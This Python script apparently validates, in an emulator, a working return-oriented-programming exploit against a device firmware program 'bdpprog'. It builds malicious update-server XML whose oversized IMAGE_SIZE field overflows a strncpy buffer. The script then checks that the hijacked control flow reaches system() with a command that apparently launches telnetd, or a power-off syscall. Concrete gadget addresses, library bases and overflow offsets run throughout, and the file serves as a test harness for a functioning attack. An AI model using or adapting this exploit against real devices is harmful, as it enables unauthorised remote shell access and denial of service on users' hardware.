#!/usr/bin/env python3
"""End-to-end (emulated) validation of the A-build update overflow flow.

1. Expat round-trip: parse the served XML with the real Expat, collect
   IMAGE_SIZE character data, compare byte-for-byte with the payload.
2. Unicorn: load bdpprog (ET_EXEC @ 0x8000), libc, libxml2.
   - call libc strncpy(dst=r7+0x10, src=payload, n=len) exactly like the parser
   - verify the saved PC at r7+0x34 was overwritten with the first gadget
   - execute the real Thumb epilogue at 0x86c78e
   - follow the chain to system()/svc and verify arguments
   - call the digits-only helper 0x86c310 with the payload (must return 0)
"""
import io, sys, struct, contextlib, os
import xml.parsers.expat as expat

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
with contextlib.redirect_stdout(io.StringIO()):
    import rop_a_telnetd as TD
    import rop_a_poweroff as PO

BASE_LIBC = 0x408fe000
BASE_XML2 = 0x4045d000
BDPP = os.environ.get('BDPP', './extraido-A/usr/local/bin/bdpprog')
LIBC = os.environ.get('LIBC', './libc-2.12.2.so')
XML2 = os.environ.get('XML2', './extraido-A/usr/lib/libxml2.so.2.7.6')
STRNCPY = BASE_LIBC + 0x72260          # glibc strncpy
EPILOGUE = 0x86c78e                    # bdpprog: mov sp,r7 ; add sp,#0x2c ; pop {r4,r7,pc}
DIGIT_HELPER = 0x86c310

def expat_size(xml_bytes):
    out = []
    stack = []
    def start(name, attrs):
        stack.append(name)
    def end(name):
        stack.pop()
    def chars(data):
        if stack and stack[-1] == 'IMAGE_SIZE':
            out.append(data.encode('utf-8'))
    p = expat.ParserCreate('utf-8')
    p.StartElementHandler = start
    p.EndElementHandler = end
    p.CharacterDataHandler = chars
    p.Parse(xml_bytes, True)
    return b''.join(out)

def load_elf(uc, path, base):
    from elftools.elf.elffile import ELFFile
    with open(path, 'rb') as f:
        elf = ELFFile(f)
        for seg in elf.iter_segments():
            if seg['p_type'] == 'PT_LOAD':
                uc.mem_write(base + seg['p_vaddr'], seg.data())

def load_bdpprog(uc):
    data = open(BDPP, 'rb').read()
    uc.mem_map(0x8000, 0x1700000 - 0x8000)
    # segment 1: offset 0, vaddr 0x8000, filesz 0x131ba84
    uc.mem_write(0x8000, data[0:0x131ba84])
    # segment 2: offset 0x131c000, vaddr 0x132c000, filesz 0x142618
    uc.mem_write(0x132c000, data[0x131c000:0x131c000+0x142618])

def run_flow(payload, mode):
    from unicorn import Uc, UC_ARCH_ARM, UC_MODE_ARM, UcError, UC_HOOK_CODE
    from unicorn.arm_const import (UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_R2,
                                   UC_ARM_REG_R3, UC_ARM_REG_R4, UC_ARM_REG_R5,
                                   UC_ARM_REG_R6, UC_ARM_REG_R7, UC_ARM_REG_SP,
                                   UC_ARM_REG_PC, UC_ARM_REG_LR, UC_ARM_REG_CPSR)
    uc = Uc(UC_ARCH_ARM, UC_MODE_ARM)
    uc.mem_map(0x40000000, 0x1400000)
    load_elf(uc, LIBC, BASE_LIBC)
    load_elf(uc, XML2, BASE_XML2)
    load_bdpprog(uc)
    STACK = 0xbe000000
    uc.mem_map(STACK, 0x40000)
    SRC = 0x41300000
    uc.mem_write(SRC, payload)
    frame = STACK + 0x8000
    dst = frame + 0x10
    # --- 1. real libc strncpy(dst, src, len) ---
    for r in range(13):
        uc.reg_write(r, 0)
    uc.reg_write(UC_ARM_REG_R0, dst)
    uc.reg_write(UC_ARM_REG_R1, SRC)
    uc.reg_write(UC_ARM_REG_R2, len(payload))
    uc.reg_write(UC_ARM_REG_SP, STACK + 0x1000)
    RET = 0x0BAD0000
    uc.reg_write(UC_ARM_REG_LR, RET)
    uc.emu_start(STRNCPY, RET, count=200000)
    saved_pc = int.from_bytes(uc.mem_read(frame + 0x34, 4), 'little')
    assert saved_pc == 0x4091d448, hex(saved_pc)
    assert bytes(uc.mem_read(dst, len(payload))) == payload
    print(f'  [strncpy] {len(payload)} bytes -> r7+0x10, saved PC = {saved_pc:08x} OK')
    # --- 2. digits-only helper must return 0 (payload starts with 'A') ---
    uc.reg_write(UC_ARM_REG_R0, dst)
    uc.reg_write(UC_ARM_REG_SP, STACK + 0x2000)
    uc.reg_write(UC_ARM_REG_LR, RET + 4)
    uc.emu_start(DIGIT_HELPER | 1, RET + 4, count=50000)
    assert uc.reg_read(UC_ARM_REG_R0) == 0
    print('  [helper 0x86c310] payload -> 0 OK (no crash)')
    # --- 3. execute the real Thumb epilogue, then the chain ---
    uc.reg_write(UC_ARM_REG_R7, frame)
    uc.reg_write(UC_ARM_REG_SP, STACK + 0x3000)
    if mode == 'system':
        TARGET = BASE_LIBC + 0x35214 + 0x0  # system; may be reached via adder -> 0x40933214
        TARGET = 0x40933214
        SVC = None
    else:
        TARGET = 0x409bd584                   # svc inside reboot()
        SVC = TARGET
    hits = []
    def hook(uc, addr, size, user):
        if addr == TARGET:
            regs = (uc.reg_read(UC_ARM_REG_R0), uc.reg_read(UC_ARM_REG_R1),
                    uc.reg_read(UC_ARM_REG_R2), uc.reg_read(UC_ARM_REG_R3),
                    uc.reg_read(UC_ARM_REG_R7))
            hits.append(regs)
            if mode == 'system':
                mem = bytes(uc.mem_read(regs[0], 48))
                print(f'  [flow] HIT system r0={regs[0]:08x} r3={regs[3]:08x}')
                print(f'  [flow] cmd={mem!r}')
            else:
                print(f'  [flow] HIT svc r0={regs[0]:08x} r1={regs[1]:08x} r2={regs[2]:08x} r7={regs[4]}')
            uc.emu_stop()
    uc.hook_add(UC_HOOK_CODE, hook)
    try:
        uc.emu_start(EPILOGUE | 1, 0, count=200000)
    except UcError as e:
        print('  ERR', e, 'pc=%08x' % uc.reg_read(UC_ARM_REG_PC))
        raise
    assert hits, 'target not reached'
    if mode == 'system':
        r0, r1, r2, r3, r7v = hits[-1]
        assert r0 == TD.CMD and r3 == 0x40933214
        assert bytes(uc.mem_read(r0, 40)).decode() == TD.COMMAND
        print('  [flow] system(cmd) OK')
    else:
        r0, r1, r2, r3, r7v = hits[-1]
        assert (r0, r1, r2, r7v) == (0xfee1dead, 0x28121969, 0x4321fedc, 88)
        print('  [flow] reboot(POWER_OFF) OK')

def main():
    print('=== Expat round-trip ===')
    TD.write_response('/tmp/flow_telnetd.xml')
    PO.write_response('/tmp/flow_poweroff.xml')
    x1 = open('/tmp/flow_telnetd.xml', 'rb').read()
    x2 = open('/tmp/flow_poweroff.xml', 'rb').read()
    s1 = expat_size(x1); s2 = expat_size(x2)
    assert s1 == TD.payload, (len(s1), len(TD.payload))
    assert s2 == PO.payload, (len(s2), len(PO.payload))
    print(f'  telnetd: {len(s1)} bytes identical; poweroff: {len(s2)} bytes identical')
    print('=== Unicorn full flow: telnetd chain ===')
    run_flow(TD.payload, 'system')
    print('=== Unicorn full flow: poweroff chain ===')
    run_flow(PO.payload, 'poweroff')
    print('ALL FLOW CHECKS PASSED')

if __name__ == '__main__':
    main()
